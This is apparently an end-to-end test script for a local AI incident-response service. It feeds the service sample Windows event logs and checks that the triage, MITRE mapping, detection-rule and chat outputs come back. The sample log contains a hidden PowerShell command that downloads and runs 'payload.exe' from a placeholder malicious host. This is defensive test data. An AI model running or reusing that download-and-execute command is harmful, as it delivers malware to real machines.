// Full end-to-end verification after supervisor routing fix
const BASE = 'http://localhost:3000';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Wait for server
let up = false;
for (let i = 0; i < 30; i++) {
  try {
    const r = await fetch(`${BASE}/api/health`);
    if (r.ok) { up = true; break; }
  } catch (e) {}
  await sleep(1000);
}
if (!up) {
  console.log('❌ Server not up');
  process.exit(1);
}
console.log('✅ Server is UP');

// Create a fresh incident
const rawLogs = `2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'"
2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" CreationTime="2026-07-19T08:30:45Z"
2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"`;

const createRes = await fetch(`${BASE}/api/incidents`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ title: 'Verify Full Pipeline', rawLogs, autoMode: true })
});
const created = await createRes.json();
console.log(`✅ Created incident ${created.id} riskScore=${created.riskScore}`);

// Run auto-execute pipeline
const aeRes = await fetch(`${BASE}/api/incidents/${created.id}/auto-execute`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' }
});
const result = await aeRes.json();
console.log('\n=== PIPELINE RESULTS ===');
console.log(`status=${result.status}`);
console.log(`currentAgent=${result.currentAgent}`);
console.log(`riskScore=${result.riskScore}`);
console.log(`triageDetails.severity=${result.triageDetails?.severity}`);
console.log(`mitreMappings=${Array.isArray(result.mitreMappings) ? result.mitreMappings.length : typeof result.mitreMappings}`);
console.log(`hypotheses=${Array.isArray(result.hypotheses) ? result.hypotheses.length : typeof result.hypotheses}`);
console.log(`timeline=${Array.isArray(result.timeline) ? result.timeline.length : typeof result.timeline}`);
console.log(`attackStory=${Array.isArray(result.attackStory) ? result.attackStory.length : typeof result.attackStory}`);
console.log(`predictions=${Array.isArray(result.predictions) ? result.predictions.length : typeof result.predictions}`);
console.log(`detectionRules=${Array.isArray(result.detectionRules) ? result.detectionRules.length : typeof result.detectionRules}`);

if (Array.isArray(result.attackStory) && result.attackStory.length > 0) {
  console.log('\n--- Attack Story Sample ---');
  console.log(JSON.stringify(result.attackStory[0], null, 2).slice(0, 500));
}
if (Array.isArray(result.predictions) && result.predictions.length > 0) {
  console.log('\n--- Predictions Sample ---');
  console.log(JSON.stringify(result.predictions[0], null, 2).slice(0, 400));
}
if (Array.isArray(result.detectionRules) && result.detectionRules.length > 0) {
  console.log('\n--- Detection Rule Sample ---');
  console.log(JSON.stringify(result.detectionRules[0], null, 2).slice(0, 400));
}

// Chat test
const chatRes = await fetch(`${BASE}/api/incidents/${created.id}/chat`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ message: 'What is the most critical finding in this incident?' })
});
const chat = await chatRes.json();
const lastMsg = chat.history?.[chat.history.length - 1]?.content || '';
console.log('\n=== CHAT ===');
console.log(`chat response (${lastMsg.length} chars): ${lastMsg.slice(0, 200)}`);

const PASS = 
  Array.isArray(result.attackStory) && result.attackStory.length > 0 &&
  Array.isArray(result.predictions) && result.predictions.length > 0 &&
  Array.isArray(result.detectionRules) && result.detectionRules.length > 0 &&
  Array.isArray(result.mitreMappings) && result.mitreMappings.length > 0 &&
  !lastMsg.startsWith('Local Sandbox');

console.log('\n' + (PASS ? '✅ ALL AI FEATURES WORKING' : '❌ SOME FEATURES STILL MISSING'));
process.exit(0);

